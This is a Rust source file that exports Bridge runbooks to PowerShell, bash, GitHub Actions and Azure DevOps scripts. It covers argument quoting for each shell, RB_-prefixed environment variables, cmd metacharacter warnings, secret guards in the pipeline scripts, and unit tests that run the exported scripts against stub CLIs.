//! Runbook exports: PowerShell, bash, GitHub Actions and Azure DevOps.
//! This is the only place in Bridge that quotes for a shell. Everything else passes argv arrays.
//! Exports are deterministic (no timestamps or versions), so the goldens stay stable.
use super::{parts, Part, RunbookFile, Step, Variable};
use serde::{Deserialize, Serialize};

mod flow;
#[cfg(test)]
mod harness;

pub use super::yaml_str;

#[derive(Serialize, Deserialize, Clone, Copy, Debug, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub enum Target {
    PowerShell,
    Bash,
    GitHubActions,
    AzureDevOps,
}

impl Target {
    pub fn extension(&self) -> &'static str {
        match self {
            Target::PowerShell => "ps1",
            Target::Bash => "sh",
            Target::GitHubActions => "github.yml",
            Target::AzureDevOps => "azure-pipelines.yml",
        }
    }

    fn display(&self) -> &'static str {
        match self {
            Target::PowerShell => "PowerShell",
            Target::Bash => "bash",
            Target::GitHubActions => "GitHub Actions",
            Target::AzureDevOps => "Azure DevOps",
        }
    }
}

/// The bytes written to disk. PowerShell 5.1 reads a BOM-less file as ANSI, so `.ps1` gets a UTF-8 BOM.
pub fn export_bytes(target: Target, text: &str) -> Vec<u8> {
    let mut out = Vec::with_capacity(text.len() + 3);
    if target == Target::PowerShell {
        out.extend_from_slice(&[0xEF, 0xBB, 0xBF]);
    }
    out.extend_from_slice(text.as_bytes());
    out
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct ExportPreview {
    pub text: String,
    pub warnings: Vec<String>,
}

const SIGN_IN: &str = "# Exported from Bridge. Sign in first (az login / pac auth create).";
/// What cmd runs or changes when PowerShell starts `az.cmd` or `pac.cmd`: its operators, `%` and `!`,
/// `"`, a `)` that closes the `IF EXIST (...)` block around `%*`, and line breaks (the rest of the
/// command line is dropped) and carriage returns (dropped). Mirrored by `Assert-RbValue` in `export/flow.rs`.
const CMD_META: [char; 12] = ['&', '|', '<', '>', '^', '%', '"', '!', '(', ')', '\r', '\n'];
/// PowerShell adds these to every advanced script (one with `[Parameter(Mandatory)]`), with their aliases.
const PS_COMMON: &[&str] = &[
    "verbose", "vb", "debug", "db", "erroraction", "ea", "warningaction", "wa", "informationaction", "infa",
    "errorvariable", "ev", "warningvariable", "wv", "informationvariable", "iv", "outvariable", "ov",
    "outbuffer", "ob", "pipelinevariable", "pv", "progressaction", "proga",
];

/// The prefix for every env and secret name an export reads. Writing: a runbook variable such as
/// `bash_env`, `ld_preload` or `github_token` must never become a name the runner, bash or a tool reads
/// (`BASH_ENV` runs code). Reading: an ambient `HOSTNAME`, `NAME` or `USERNAME` must never stand in for
/// a runbook variable. A denylist can't cover either direction, so every target uses the prefix.
const ENV_PREFIX: &str = "RB_";

/// `vault` becomes `RB_VAULT`.
fn env_name(var: &str) -> String {
    format!("{ENV_PREFIX}{}", var.to_ascii_uppercase())
}

/// `^[A-Za-z0-9_@%+=:,./-]+$`
fn bash_bare(s: &str) -> bool {
    !s.is_empty() && s.chars().all(|c| c.is_ascii_alphanumeric() || "_@%+=:,./-".contains(c))
}

fn bash_quote(s: &str) -> String {
    if bash_bare(s) {
        s.to_string()
    } else {
        format!("'{}'", s.replace('\'', r"'\''"))
    }
}

/// One shell word for bash. Literals are bare when safe, otherwise single-quoted; variables are `"${RB_X}"`.
pub fn bash_word(parts: &[Part]) -> String {
    bash_word_in(parts, None)
}

/// `bash_word` inside a loop: the `each` variable is the current item, `"${rb_item}"`.
fn bash_word_in(parts: &[Part], each: Option<&str>) -> String {
    parts
        .iter()
        .map(|p| match p {
            Part::Lit(l) => bash_quote(l),
            Part::Var(v) if Some(v.as_str()) == each => "\"${rb_item}\"".to_string(),
            Part::Var(v) => format!("\"${{{}}}\"", env_name(v)),
        })
        .collect()
}

/// A PowerShell single-quoted string. PowerShell also ends a single-quoted string at the smart single
/// quotes, so they are doubled too.
fn ps_quote(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('\'');
    for c in s.chars() {
        if matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201A}' | '\u{201B}') {
            out.push(c);
        }
        out.push(c);
    }
    out.push('\'');
    out
}

/// `^--?[A-Za-z][A-Za-z0-9-]*$`
fn ps_flag(s: &str) -> bool {
    let body = s.strip_prefix("--").or_else(|| s.strip_prefix('-')).unwrap_or("");
    let mut chars = body.chars();
    chars.next().is_some_and(|c| c.is_ascii_alphabetic()) && chars.all(|c| c.is_ascii_alphanumeric() || c == '-')
}

/// Bare in argument mode: `^[A-Za-z0-9_\-./:=+%\\]+$`, and either not starting with `-` or a plain flag.
/// A word starting with a digit, `.` or `+` is quoted as well, because PowerShell would read it as a
/// number (`1kb`, `0x10`, `.5`) and could pass a different text.
fn ps_bare(s: &str) -> bool {
    !s.is_empty()
        && s.chars().all(|c| c.is_ascii_alphanumeric() || "_-./:=+%\\".contains(c))
        && !s.starts_with(|c: char| c.is_ascii_digit() || c == '.' || c == '+')
        && (!s.starts_with('-') || ps_flag(s))
}

/// One argument for PowerShell. A mixed word becomes an expression, e.g. `('--tags=env=' + $env)`.
pub fn ps_word(parts: &[Part]) -> String {
    ps_word_in(parts, None)
}

/// `ps_word` inside a loop: the `each` variable is the current item, `$rb_item`.
fn ps_word_in(parts: &[Part], each: Option<&str>) -> String {
    let var = |v: &str| if Some(v) == each { "$rb_item".to_string() } else { format!("${v}") };
    match parts {
        [Part::Lit(l)] if ps_bare(l) => l.clone(),
        [Part::Lit(l)] => ps_quote(l),
        [Part::Var(v)] => var(v),
        _ => {
            let items: Vec<String> = parts
                .iter()
                .map(|p| match p {
                    Part::Lit(l) => ps_quote(l),
                    Part::Var(v) => var(v),
                })
                .collect();
            format!("({})", items.join(" + "))
        }
    }
}

/// A comment line's text. Line breaks of any kind become spaces, so the text can't leave the comment.
fn comment(s: &str) -> String {
    let clean: String = s
        .chars()
        .map(|c| if c.is_control() || matches!(c, '\u{2028}' | '\u{2029}') { ' ' } else { c })
        .collect();
    let clean = clean.trim_end();
    if clean.is_empty() {
        "#".to_string()
    } else {
        format!("# {clean}")
    }
}

fn header(rb: &RunbookFile, out: &mut Vec<String>) {
    out.push(comment(&rb.name));
    if let Some(desc) = &rb.description {
        for line in desc.split(['\n', '\r']).filter(|l| !l.is_empty()) {
            out.push(comment(line));
        }
    }
    out.push(SIGN_IN.to_string());
}

fn parsed(step: &Step, n: usize) -> Result<Vec<Vec<Part>>, String> {
    step.argv.iter().map(|a| parts(a).map_err(|e| format!("Step {n}: {e}"))).collect()
}

fn label<'a>(rb: &'a RunbookFile, name: &'a str) -> &'a str {
    rb.variables.get(name).and_then(|v| v.label.as_deref()).unwrap_or(name)
}

fn uses(p: &[Vec<Part>], var: &str) -> bool {
    p.iter().flatten().any(|x| matches!(x, Part::Var(v) if v == var))
}

fn lits(p: &[Part]) -> impl Iterator<Item = &str> {
    p.iter().filter_map(|x| match x {
        Part::Lit(l) => Some(l.as_str()),
        Part::Var(_) => None,
    })
}

/// Every piece of runbook text that lands in an export, with where it came from.
fn texts(rb: &RunbookFile) -> Result<Vec<(String, String)>, String> {
    let mut out = vec![("The name".to_string(), rb.name.clone())];
    if let Some(d) = &rb.description {
        out.push(("The description".to_string(), d.clone()));
    }
    for (name, var) in &rb.variables {
        for t in [&var.label, &var.default].into_iter().flatten() {
            out.push((format!("Variable {name}"), t.clone()));
        }
    }
    for (i, step) in rb.steps.iter().enumerate() {
        let n = i + 1;
        out.push((format!("Step {n}"), step.title.clone()));
        for p in parsed(step, n)? {
            out.extend(lits(&p).map(|l| (format!("Step {n}"), l.to_string())));
        }
    }
    Ok(out)
}

fn place(where_: &str) -> String {
    // "The name" reads as "the name" mid-sentence; "Step 2" and "Variable x" keep their capital.
    where_.strip_prefix("The ").map_or_else(|| where_.to_string(), |rest| format!("the {rest}"))
}

/// Refuses what a target can't carry safely: template syntax the CI service would evaluate, a NUL
/// (no shell can hold one), and, for YAML targets, control characters and line separators.
fn refusals(rb: &RunbookFile, target: Target) -> Result<(), String> {
    let (tokens, evaluator): (&[&str], &str) = match target {
        Target::GitHubActions => (&["${{"], "GitHub"),
        Target::AzureDevOps => (&["${{", "$(", "$["], "Azure DevOps"),
        _ => (&[], ""),
    };
    let ci = !tokens.is_empty();
    for (where_, text) in texts(rb)? {
        if let Some(t) = tokens.iter().find(|t| text.contains(**t)) {
            return Err(format!(
                "{} can't export this runbook: {} contains {t}, which {evaluator} would evaluate.",
                target.display(),
                place(&where_)
            ));
        }
        if text.contains('\0') {
            return Err(format!("{} can't export this runbook: {} contains a NUL character.", target.display(), place(&where_)));
        }
        // The description only reaches comments, which `comment` cleans. A literal may span lines.
        let bad = |c: char| (c.is_control() && c != '\t' && c != '\n') || matches!(c, '\u{2028}' | '\u{2029}');
        if ci && where_ != "The description" && text.chars().any(bad) {
            return Err(format!(
                "{} can't export this runbook: {} contains a control character, which a YAML file can't hold.",
                target.display(),
                place(&where_)
            ));
        }
    }
    Ok(())
}

/// PowerShell 7.3's `Standard` argument passing is needed when Windows PowerShell 5.1 would change a
/// value on its way to a native program: it strips embedded `"`, drops empty arguments, and mangles a
/// value that has whitespace and ends in `\`.
fn needs_ps7(rb: &RunbookFile) -> Result<bool, String> {
    let risky = |s: &str| s.contains('"') || s.is_empty() || (s.contains(char::is_whitespace) && s.ends_with('\\'));
    if rb.variables.values().filter_map(|v| v.default.as_deref()).any(risky) {
        return Ok(true);
    }
    for (i, step) in rb.steps.iter().enumerate() {
        for (el, p) in step.argv.iter().zip(parsed(step, i + 1)?) {
            let ends_slash = matches!(p.last(), Some(Part::Lit(l)) if l.ends_with('\\'));
            // A variable's value may bring the whitespace, so a trailing `\` after one counts too.
            let spaced = el.contains(char::is_whitespace) || p.iter().any(|x| matches!(x, Part::Var(_)));
            if lits(&p).any(|l| l.contains('"')) || el.is_empty() || (ends_slash && spaced) {
                return Ok(true);
            }
        }
    }
    Ok(false)
}

fn metachars(s: &str) -> Vec<char> {
    let mut found = Vec::new();
    for c in s.chars() {
        if CMD_META.contains(&c) && !found.contains(&c) {
            found.push(c);
        }
    }
    found
}

/// The characters for a message. A line break or carriage return can't be printed, so it is named.
fn joined(chars: &[char]) -> String {
    chars
        .iter()
        .map(|c| match c {
            '\n' => "a line break".to_string(),
            '\r' => "a carriage return".to_string(),
            c => c.to_string(),
        })
        .collect::<Vec<_>>()
        .join(" ")
}

/// A value shown inside backticks in a warning, with line breaks written as `\n` and `\r`.
fn shown(s: &str) -> String {
    s.replace('\r', "\\r").replace('\n', "\\n")
}

fn uses_cmd_shim(cli: &str) -> bool {
    matches!(cli, "az" | "pac" | "func")
}

/// Values that cmd could split or change when PowerShell starts `az.cmd`, `pac.cmd`, or `func.cmd` (ruling 20).
/// Native `.exe` CLIs (`kubectl`, `azd`) do not go through cmd.exe.
///
/// Precondition: `rb` has passed `validate`. A step whose argv doesn't parse is skipped, not reported
/// (`export` itself returns that parse error first).
pub fn cmd_warnings(rb: &RunbookFile) -> Vec<String> {
    let steps: Vec<(usize, &Step, Vec<Vec<Part>>)> =
        rb.steps.iter().enumerate().filter_map(|(i, s)| parsed(s, i + 1).ok().map(|p| (i + 1, s, p))).collect();
    let cli = |s: &Step| s.argv.first().cloned().unwrap_or_else(|| "az".to_string());
    let tail = |cli: &str| format!("On Windows, {cli} runs through {cli}.cmd, which can split or change this value.");
    let mut out = Vec::new();
    for (name, var) in &rb.variables {
        let Some(default) = &var.default else { continue };
        let found = metachars(default);
        if found.is_empty() {
            continue;
        }
        let program = steps.iter().find(|(_, _, p)| uses(p, name)).map_or_else(|| "az".to_string(), |(_, s, _)| cli(s));
        if !uses_cmd_shim(&program) {
            continue;
        }
        let who = var.label.as_ref().map_or_else(|| format!("Variable {name}"), |l| format!("Variable {name} ({l})"));
        out.push(format!("{who}: the default `{}` contains {}. {}", shown(default), joined(&found), tail(&program)));
    }
    for (n, step, p) in &steps {
        let program = cli(step);
        if !uses_cmd_shim(&program) {
            continue;
        }
        for (el, part) in step.argv.iter().zip(p) {
            let found = metachars(&lits(part).collect::<String>());
            if !found.is_empty() {
                out.push(format!(
                    "Step {n} ({}): `{}` contains {}. {}",
                    step.title,
                    shown(el),
                    joined(&found),
                    tail(&program)
                ));
            }
        }
    }
    out
}

fn bash_line(p: &[Vec<Part>]) -> String {
    p.iter().map(|w| bash_word(w)).collect::<Vec<_>>().join(" ")
}

fn bash(rb: &RunbookFile) -> Result<String, String> {
    let mut out = vec!["#!/usr/bin/env bash".to_string()];
    header(rb, &mut out);
    out.push("set -euo pipefail".to_string());
    if flow::uses_keep(rb) {
        out.push(flow::BASH_HELPERS.to_string());
    }
    if flow::uses_loop(rb) {
        out.push("rb_status=0".to_string());
    }
    if let Some((first, _)) = flow::typed(rb).next() {
        out.push(String::new());
        out.push(format!(
            "# Variables. Set each one as RB_ plus its name in capitals, for example {}.",
            env_name(first)
        ));
    }
    for (name, var) in flow::typed(rb) {
        out.push(flow::bash_variable(rb, name, var));
    }
    if let Some(unset) = flow::bash_unset_kept(rb) {
        if flow::typed(rb).next().is_none() {
            out.push(String::new());
        }
        out.push("# Kept from step results below, never read from the environment.".to_string());
        out.push(unset);
    }
    for (i, step) in rb.steps.iter().enumerate() {
        let n = i + 1;
        out.push(String::new());
        out.extend(flow::bash_step(rb, n, step, &parsed(step, n)?));
    }
    if flow::uses_loop(rb) {
        out.push(String::new());
        out.push("exit \"$rb_status\"".to_string());
    }
    Ok(out.join("\n") + "\n")
}

fn powershell(rb: &RunbookFile) -> Result<String, String> {
    let params: Vec<(&String, &super::Variable)> = flow::typed(rb).filter(|(_, v)| !v.secret).collect();
    if params.iter().any(|(_, v)| v.default.is_none()) {
        if let Some((name, _)) = params.iter().find(|(n, _)| PS_COMMON.contains(&n.as_str())) {
            return Err(format!(
                "PowerShell can't export this runbook: the variable {name} has the name of a PowerShell common parameter. Rename it."
            ));
        }
    }
    let ps7 = needs_ps7(rb)?;
    let mut out = Vec::new();
    header(rb, &mut out);
    if ps7 {
        out.push("#Requires -Version 7.3".to_string());
    }
    if !params.is_empty() {
        let lines: Vec<String> = params
            .iter()
            .map(|(name, v)| match &v.default {
                Some(d) => format!("    [string]${name} = {}", ps_quote(d)),
                None if v.list => format!("    [Parameter(Mandatory)][string[]]${name}"),
                None => format!("    [Parameter(Mandatory)][string]${name}"),
            })
            .collect();
        out.push("param(".to_string());
        out.push(lines.join(",\n"));
        out.push(")".to_string());
    }
    out.push("$ErrorActionPreference = 'Stop'".to_string());
    if ps7 {
        out.push("$PSNativeCommandArgumentPassing = 'Standard'".to_string());
    }
    if flow::uses_keep(rb) || flow::uses_loop(rb) {
        out.push(flow::PS_CHECK.to_string());
    }
    if flow::uses_keep(rb) {
        out.push(flow::PS_HELPERS.to_string());
    }
    if flow::uses_loop(rb) {
        out.push("$rb_status = 0".to_string());
    }
    for (name, _) in flow::typed(rb).filter(|(_, v)| v.secret) {
        out.push(format!("${name} = $env:{}", env_name(name)));
        out.push(format!(
            "if (-not ${name}) {{ ${name} = [System.Net.NetworkCredential]::new('', (Read-Host -AsSecureString {})).Password }}",
            ps_quote(label(rb, name))
        ));
    }
    for (name, _) in flow::typed(rb).filter(|(_, v)| v.list) {
        out.push(flow::ps_list_filled(rb, name));
    }
    for (i, step) in rb.steps.iter().enumerate() {
        let n = i + 1;
        out.push(String::new());
        out.extend(flow::ps_step(rb, n, step, &parsed(step, n)?));
    }
    if flow::uses_loop(rb) {
        out.push(String::new());
        out.push("exit $rb_status".to_string());
    }
    Ok(out.join("\n") + "\n")
}

/// Indents every physical line of `text`, including lines inside a multi-line literal.
fn block(text: &str, indent: usize) -> String {
    let pad = " ".repeat(indent);
    text.split('\n').map(|l| format!("{pad}{l}")).collect::<Vec<_>>().join("\n")
}

/// One line per secret the step uses, run before its command. When the CI service didn't supply the
/// secret, the step stops with a message that names it, and never prints the value. GitHub passes a
/// missing secret as an empty string. Azure DevOps leaves an undefined macro as its own text, so the
/// value `$(RB_X)` is refused too. Azure DevOps also expands `$(RB_X)` in script text, so the guard
/// writes it split, as `'$''(RB_X)'`: a defined secret is never inlined into the script.
fn secret_guards(rb: &RunbookFile, p: &[Vec<Part>], target: Target) -> Vec<String> {
    rb.variables
        .iter()
        .filter(|(name, v)| v.secret && uses(p, name) && crate::runbooks::flow::keeper(rb, name).is_none())
        .map(|(name, _)| {
            let x = env_name(name);
            let (test, kind) = match target {
                Target::AzureDevOps => {
                    (format!("[ -n \"${{{x}:-}}\" ] && [ \"${{{x}}}\" != '$''({x})' ]"), "a secret pipeline variable")
                }
                _ => (format!("[ -n \"${{{x}:-}}\" ]"), "a repository secret"),
            };
            let msg = format!("Add {kind} named {x} ({}). The step stopped before running its command.", label(rb, name));
            format!("{test} || {{ echo {} >&2; exit 1; }}", bash_quote(&msg))
        })
        .collect()
}

/// A CI step's script: its secret guards, then its command.
fn ci_script(rb: &RunbookFile, p: &[Vec<Part>], target: Target) -> String {
    let mut lines = secret_guards(rb, p, target);
    lines.push(bash_line(p));
    lines.join("\n")
}

/// A list input is one comma-separated string in CI, so its description says so.
fn ci_label(rb: &RunbookFile, name: &str, v: &Variable) -> String {
    if v.list {
        format!("{} (comma-separated)", label(rb, name))
    } else {
        label(rb, name).to_string()
    }
}

fn github_env(rb: &RunbookFile, wanted: impl Fn(&str) -> bool) -> Vec<String> {
    flow::typed(rb)
        .filter(|(name, _)| wanted(name))
        .map(|(name, v)| {
            let x = env_name(name);
            if v.secret {
                format!("          {x}: ${{{{ secrets.{x} }}}}")
            } else {
                format!("          {x}: ${{{{ inputs.{name} }}}}")
            }
        })
        .collect()
}

fn github(rb: &RunbookFile) -> Result<String, String> {
    let mut out = Vec::new();
    header(rb, &mut out);
    out.push(format!("name: {}", yaml_str(&rb.name)));
    out.push("on:".to_string());
    let inputs: Vec<_> = flow::typed(rb).filter(|(_, v)| !v.secret).collect();
    if inputs.is_empty() {
        out.push("  workflow_dispatch: {}".to_string());
    } else {
        out.push("  workflow_dispatch:".to_string());
        out.push("    inputs:".to_string());
        for (name, v) in inputs {
            out.push(format!("      {name}:"));
            out.push(format!("        description: {}", yaml_str(&ci_label(rb, name, v))));
            out.push(format!("        required: {}", v.default.is_none()));
            if let Some(d) = &v.default {
                out.push(format!("        default: {}", yaml_str(d)));
            }
        }
    }
    out.push("jobs:".to_string());
    out.push("  run:".to_string());
    out.push("    runs-on: ubuntu-latest".to_string());
    if rb.steps.is_empty() {
        out.push("    steps: []".to_string());
        return Ok(out.join("\n") + "\n");
    }
    out.push("    steps:".to_string());
    if flow::uses_keep(rb) {
        // A kept value lives in a script variable, so the whole runbook is one step.
        let script = flow::ci_one_step_script(rb, Target::GitHubActions)?;
        out.push(format!("      - name: {}", yaml_str(&rb.name)));
        out.push("        shell: bash".to_string());
        let env = github_env(rb, |_| true);
        if !env.is_empty() {
            out.push("        env:".to_string());
            out.extend(env);
        }
        out.push("        run: |".to_string());
        out.push(block(&script, 10));
        return Ok(out.join("\n") + "\n");
    }
    for (i, step) in rb.steps.iter().enumerate() {
        let p = parsed(step, i + 1)?;
        out.push(format!("      - name: {}", yaml_str(&step.title)));
        out.push("        shell: bash".to_string());
        let env = github_env(rb, |name| uses(&p, name));
        if !env.is_empty() {
            out.push("        env:".to_string());
            out.extend(env);
        }
        if !step.stop_on_failure {
            out.push("        continue-on-error: true".to_string());
        }
        out.push("        run: |".to_string());
        let script = if step.for_each.is_some() {
            format!("set -euo pipefail\n{}", flow::ci_loop_script(rb, i + 1, step, &p, Target::GitHubActions))
        } else {
            ci_script(rb, &p, Target::GitHubActions)
        };
        out.push(block(&script, 10));
    }
    Ok(out.join("\n") + "\n")
}

fn ado_env(rb: &RunbookFile, wanted: impl Fn(&str) -> bool) -> Vec<String> {
    flow::typed(rb)
        .filter(|(name, _)| wanted(name))
        .map(|(name, v)| {
            let x = env_name(name);
            if v.secret {
                format!("      {x}: $({x})")
            } else {
                format!("      {x}: ${{{{ parameters.{name} }}}}")
            }
        })
        .collect()
}

fn azure_devops(rb: &RunbookFile) -> Result<String, String> {
    let mut out = Vec::new();
    header(rb, &mut out);
    out.push("trigger: none".to_string());
    out.push("pool:".to_string());
    out.push("  vmImage: ubuntu-latest".to_string());
    let params: Vec<_> = flow::typed(rb).filter(|(_, v)| !v.secret).collect();
    if !params.is_empty() {
        out.push("parameters:".to_string());
        for (name, v) in params {
            out.push(format!("  - name: {name}"));
            out.push(format!("    displayName: {}", yaml_str(&ci_label(rb, name, v))));
            out.push("    type: string".to_string());
            if let Some(d) = &v.default {
                out.push(format!("    default: {}", yaml_str(d)));
            }
        }
    }
    if rb.steps.is_empty() {
        out.push("steps: []".to_string());
        return Ok(out.join("\n") + "\n");
    }
    out.push("steps:".to_string());
    if flow::uses_keep(rb) {
        let script = flow::ci_one_step_script(rb, Target::AzureDevOps)?;
        out.push("  - bash: |".to_string());
        out.push(block(&script, 6));
        out.push(format!("    displayName: {}", yaml_str(&rb.name)));
        let env = ado_env(rb, |_| true);
        if !env.is_empty() {
            out.push("    env:".to_string());
            out.extend(env);
        }
        return Ok(out.join("\n") + "\n");
    }
    for (i, step) in rb.steps.iter().enumerate() {
        let p = parsed(step, i + 1)?;
        out.push("  - bash: |".to_string());
        let script = if step.for_each.is_some() {
            flow::ci_loop_script(rb, i + 1, step, &p, Target::AzureDevOps)
        } else {
            ci_script(rb, &p, Target::AzureDevOps)
        };
        out.push(block(&format!("set -euo pipefail\n{script}"), 6));
        out.push(format!("    displayName: {}", yaml_str(&step.title)));
        let env = ado_env(rb, |name| uses(&p, name));
        if !env.is_empty() {
            out.push("    env:".to_string());
            out.extend(env);
        }
        if !step.stop_on_failure {
            out.push("    continueOnError: true".to_string());
        }
    }
    Ok(out.join("\n") + "\n")
}

/// Exports a runbook. Only the PowerShell export carries warnings (cmd metacharacters, ruling 20).
pub fn export(rb: &RunbookFile, target: Target) -> Result<ExportPreview, String> {
    refusals(rb, target)?;
    let text = match target {
        Target::PowerShell => powershell(rb)?,
        Target::Bash => bash(rb)?,
        Target::GitHubActions => github(rb)?,
        Target::AzureDevOps => azure_devops(rb)?,
    };
    let warnings = if target == Target::PowerShell { cmd_warnings(rb) } else { Vec::new() };
    Ok(ExportPreview { text, warnings })
}

#[cfg(test)]
mod tests {
    use super::super::parse_yaml;
    use super::harness::{bash_exe, calls, has_pwsh, temp_file};
    use super::*;
    use std::collections::HashMap;
    use std::path::{Path, PathBuf};
    use std::process::{Command, Output};

    const TRICKY: &str = include_str!("../../../tests/fixtures/runbooks/tricky.yaml");
    const ALL: [Target; 4] = [Target::PowerShell, Target::Bash, Target::GitHubActions, Target::AzureDevOps];

    fn tricky() -> RunbookFile {
        parse_yaml(TRICKY).unwrap()
    }

    /// The tricky fixture's values: `rg` keeps its default, `env` and `pw` are supplied.
    fn values() -> HashMap<&'static str, &'static str> {
        HashMap::from([("rg", "rg with spaces"), ("env", "prod"), ("pw", "p@ss 'x'")])
    }

    /// Each step's argv with its placeholders substituted: what az must receive.
    fn expected(rb: &RunbookFile) -> Vec<Vec<String>> {
        let vals = values();
        rb.steps
            .iter()
            .map(|s| {
                s.argv
                    .iter()
                    .map(|a| {
                        parts(a)
                            .unwrap()
                            .iter()
                            .map(|p| match p {
                                Part::Lit(l) => l.clone(),
                                Part::Var(v) => vals[v.as_str()].to_string(),
                            })
                            .collect()
                    })
                    .collect()
            })
            .collect()
    }

    /// Runs `script` with stub `az`/`pac` functions that print their argv, program first.
    /// `None` values are removed from the environment.
    fn bash_output(script: &str, env: &[(&str, Option<&str>)]) -> Option<Output> {
        let exe = bash_exe()?;
        let file = temp_file(".sh", script.as_bytes());
        let path = file.to_string_lossy().replace('\\', "/");
        let mut cmd = Command::new(exe);
        cmd.arg("-c")
            .arg(r#"rec(){ for a in "$@"; do printf "%s\0" "$a"; done; printf "\x1e\0"; }; az(){ rec az "$@"; }; pac(){ rec pac "$@"; }; source "$1""#)
            .arg("_")
            .arg(path);
        for (k, v) in env {
            match v {
                Some(v) => cmd.env(k, v),
                None => cmd.env_remove(k),
            };
        }
        Some(cmd.output().unwrap())
    }

    fn run_bash(script: &str, env: &[(&str, Option<&str>)]) -> Option<Vec<Vec<String>>> {
        let out = bash_output(script, env)?;
        assert!(out.status.success(), "bash failed: {}", String::from_utf8_lossy(&out.stderr));
        Some(calls(&out.stdout))
    }

    /// Runs `script` through PowerShell with a stub `az` function. Uses `pwsh` when found, otherwise
    /// `powershell.exe` (dropping `#Requires -Version 7.3`); `only_51` forces `powershell.exe`.
    fn run_ps(script: &str, args: &str, env: &[(&str, &str)], only_51: bool) -> Option<Vec<Vec<String>>> {
        let exe = if !only_51 && has_pwsh() {
            "pwsh"
        } else if cfg!(windows) {
            "powershell.exe"
        } else {
            return None;
        };
        let script = if exe == "powershell.exe" { script.replace("#Requires -Version 7.3\n", "") } else { script.to_string() };
        let mut bytes = vec![0xEF, 0xBB, 0xBF];
        bytes.extend_from_slice(script.as_bytes());
        let file = temp_file(".ps1", &bytes);
        let path = file.to_string_lossy().replace('\'', "''");
        let guard = if only_51 { "if ($PSVersionTable.PSVersion.Major -ne 5) { exit 99 }; " } else { "" };
        // The stub sets $LASTEXITCODE the way a native program would, for the stop-on-failure checks.
        let command = format!(
            "{guard}[Console]::OutputEncoding = [Text.UTF8Encoding]::new($false); \
             function rec {{ foreach ($a in $args) {{ [Console]::Out.Write($a); [Console]::Out.Write([char]0) }}; \
             [Console]::Out.Write([char]30); [Console]::Out.Write([char]0); $global:LASTEXITCODE = 0 }}; \
             function az {{ rec 'az' @args }}; function pac {{ rec 'pac' @args }}; \
             & '{path}' {args}"
        );
        let mut cmd = Command::new(exe);
        cmd.args(["-NoProfile", "-NonInteractive", "-Command", &command]);
        for (k, v) in env {
            cmd.env(k, v);
        }
        let out = cmd.output().unwrap();
        assert_ne!(out.status.code(), Some(99), "{exe} is not Windows PowerShell 5.1");
        assert!(
            out.status.success(),
            "{exe} failed: {}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        Some(calls(&out.stdout))
    }

    fn golden(target: Target) -> PathBuf {
        Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../tests/fixtures/runbooks/export")
            .join(format!("tricky.{}", target.extension()))
    }

    #[test]
    fn bash_words() {
        use Part::*;
        assert_eq!(bash_word(&[Lit("--name".into())]), "--name");
        assert_eq!(bash_word(&[Lit("it's".into())]), r"'it'\''s'");
        assert_eq!(bash_word(&[Lit("$HOME".into())]), "'$HOME'");
        assert_eq!(bash_word(&[Lit(String::new())]), "''");
        assert_eq!(bash_word(&[Lit("--tags=env=".into()), Var("env".into())]), r#"--tags=env="${RB_ENV}""#);
    }

    #[test]
    fn ps_words() {
        use Part::*;
        assert_eq!(ps_word(&[Lit("--name".into())]), "--name");
        // F2: a plain single-dash flag stays bare; it reaches a native command the same either way.
        assert_eq!(ps_word(&[Lit("-leading".into())]), "-leading");
        assert_eq!(ps_word(&[Lit("--%".into())]), "'--%'");
        assert_eq!(ps_word(&[Lit("‘smart’".into())]), "'‘‘smart’’'");
        assert_eq!(ps_word(&[Var("rg".into())]), "$rg");
        assert_eq!(ps_word(&[Lit("--tags=env=".into()), Var("env".into())]), "('--tags=env=' + $env)");
        // Number-like words are quoted, so PowerShell can't turn `1kb` into 1024.
        assert_eq!(ps_word(&[Lit("1kb".into())]), "'1kb'");
        assert_eq!(ps_word(&[Lit(String::new())]), "''");
    }

    #[test]
    fn yaml_strings() {
        assert_eq!(yaml_str("it's"), "'it''s'");
    }

    #[test]
    fn extensions_and_serde_names() {
        let ext: Vec<_> = ALL.iter().map(Target::extension).collect();
        assert_eq!(ext, ["ps1", "sh", "github.yml", "azure-pipelines.yml"]);
        let names = serde_json::to_value(ALL).unwrap();
        assert_eq!(names, serde_json::json!(["powerShell", "bash", "gitHubActions", "azureDevOps"]));
        let back: Target = serde_json::from_str("\"azureDevOps\"").unwrap();
        assert_eq!(back, Target::AzureDevOps);
    }

    #[test]
    fn requires_7_3_only_when_a_value_has_a_double_quote() {
        let plain = parse_yaml("name: P\nsteps:\n  - title: T\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"[].name\" ]\n").unwrap();
        let text = export(&plain, Target::PowerShell).unwrap().text;
        assert!(!text.contains("#Requires"));
        assert!(!text.contains("PSNativeCommandArgumentPassing"));
        let quoted = parse_yaml("name: Q\nsteps:\n  - title: T\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"[?name=='a'].\\\"id\\\"\" ]\n").unwrap();
        let text = export(&quoted, Target::PowerShell).unwrap().text;
        assert!(text.contains("#Requires -Version 7.3\n"));
        assert!(text.contains("$PSNativeCommandArgumentPassing = 'Standard'\n"));
    }

    #[test]
    fn requires_7_3_for_empty_values_and_a_trailing_backslash_after_whitespace() {
        // F5: Windows PowerShell 5.1 drops empty arguments and mangles `a b\` on the way to a native program.
        for case in [
            "steps:\n  - title: T\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"\" ]\n",
            "variables:\n  q: { default: \"\" }\nsteps: []\n",
            "steps:\n  - title: T\n    argv: [ \"az\", \"group\", \"list\", \"--query\", \"C:\\\\a b\\\\\" ]\n",
            "variables:\n  q: { default: \"a b\\\\\" }\nsteps: []\n",
            // The variable's value may bring the whitespace.
            "variables:\n  q: {}\nsteps:\n  - title: T\n    argv: [ \"az\", \"x\", \"--p\", \"${q}\\\\\" ]\n",
        ] {
            let rb = parse_yaml(&format!("name: E\n{case}")).unwrap();
            assert!(export(&rb, Target::PowerShell).unwrap().text.contains("#Requires -Version 7.3\n"), "{case}");
        }
        let fine = parse_yaml("name: E\nsteps:\n  - title: T\n    argv: [ \"az\", \"x\", \"--p\", \"C:\\\\dir\\\\\" ]\n").unwrap();
